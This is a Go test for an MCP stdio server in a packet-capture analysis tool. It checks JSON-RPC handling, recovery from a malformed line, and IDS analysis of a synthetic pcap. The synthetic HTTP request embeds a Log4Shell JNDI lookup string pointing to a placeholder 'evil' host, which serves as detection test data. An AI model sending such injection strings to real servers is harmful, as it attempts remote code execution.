package cmd

import (
	"bytes"
	"encoding/json"
	"strings"
	"testing"
)

func TestMCPStdioResourcesPromptsIsErrorAndRecovery(t *testing.T) {
	pcapPath := writeTempPcap(t, buildRawPacket(50000, 80, []byte("GET /?x=${jndi:ldap://evil} HTTP/1.1\r\nHost: example.com\r\n\r\n")))

	// Feed: initialize, malformed JSON line (must recover!), resources/list, resources/read,
	// prompts/list, prompts/get, tools/call (missing file -> isError:true), tools/call (valid analyze -> v2 sections).
	reqs := []string{
		`{"jsonrpc":"2.0","id":1,"method":"initialize","params":{}}`,
		`{not valid json`,
		`{"jsonrpc":"2.0","id":2,"method":"resources/list"}`,
		`{"jsonrpc":"2.0","id":3,"method":"resources/read","params":{"uri":"lamprey://rules/default"}}`,
		`{"jsonrpc":"2.0","id":4,"method":"prompts/list"}`,
		`{"jsonrpc":"2.0","id":5,"method":"prompts/get","params":{"name":"triage_pcap","arguments":{"pcap_file":"x.pcap"}}}`,
		`{"jsonrpc":"2.0","id":6,"method":"tools/call","params":{"name":"lamprey_analyze","arguments":{"pcap_file":"/no/such/file.pcap"}}}`,
		`{"jsonrpc":"2.0","id":7,"method":"tools/call","params":{"name":"lamprey_analyze","arguments":{"pcap_file":"` + strings.ReplaceAll(pcapPath, `\`, `\\`) + `"}}}`,
	}

	var out bytes.Buffer
	if err := runMCPStdio(strings.NewReader(strings.Join(reqs, "\n")+"\n"), &out); err != nil {
		t.Fatalf("runMCPStdio error: %v", err)
	}

	lines := strings.Split(strings.TrimSpace(out.String()), "\n")
	if len(lines) != len(reqs) {
		t.Fatalf("expected %d JSON-RPC responses, got %d:\n%s", len(reqs), len(lines), out.String())
	}

	parse := func(i int) map[string]interface{} {
		var m map[string]interface{}
		if err := json.Unmarshal([]byte(lines[i]), &m); err != nil {
			t.Fatalf("line %d invalid JSON: %v (%s)", i, err, lines[i])
		}
		return m
	}

	// 0: initialize advertises tools, resources, prompts
	initRes := parse(0)["result"].(map[string]interface{})
	caps := initRes["capabilities"].(map[string]interface{})
	if caps["tools"] == nil || caps["resources"] == nil || caps["prompts"] == nil {
		t.Errorf("missing capabilities: %+v", caps)
	}

	// 1: malformed line returned -32700 and did NOT terminate loop
	errObj := parse(1)["error"].(map[string]interface{})
	if int(errObj["code"].(float64)) != -32700 {
		t.Errorf("expected -32700 parse error, got %+v", errObj)
	}

	// 2 & 3: resources/list & resources/read
	if len(parse(2)["result"].(map[string]interface{})["resources"].([]interface{})) < 2 {
		t.Errorf("expected >=2 resources: %s", lines[2])
	}
	if !strings.Contains(lines[3], "Log4Shell") {
		t.Errorf("expected default rules content in resources/read: %s", lines[3])
	}

	// 4 & 5: prompts/list & prompts/get
	if len(parse(4)["result"].(map[string]interface{})["prompts"].([]interface{})) < 3 {
		t.Errorf("expected >=3 prompts: %s", lines[4])
	}
	if !strings.Contains(lines[5], "x.pcap") {
		t.Errorf("expected x.pcap in prompts/get: %s", lines[5])
	}

	// 6: tools/call with missing file sets isError: true
	res6 := parse(6)["result"].(map[string]interface{})
	if res6["isError"] != true {
		t.Errorf("expected isError=true for missing file tool call: %s", lines[6])
	}

	// 7: tools/call lamprey_analyze returns v2 IDS/HTTP/Flows counts
	res7 := parse(7)["result"].(map[string]interface{})
	if res7["isError"] == true {
		t.Errorf("unexpected isError on valid analyze: %s", lines[7])
	}
	contentText := res7["content"].([]interface{})[0].(map[string]interface{})["text"].(string)
	if !strings.Contains(contentText, `"ids_matches_found"`) || !strings.Contains(contentText, `"http_transactions_found"`) || !strings.Contains(contentText, `"flows_found"`) {
		t.Errorf("expected v2 counts in lamprey_analyze response: %s", contentText)
	}
}
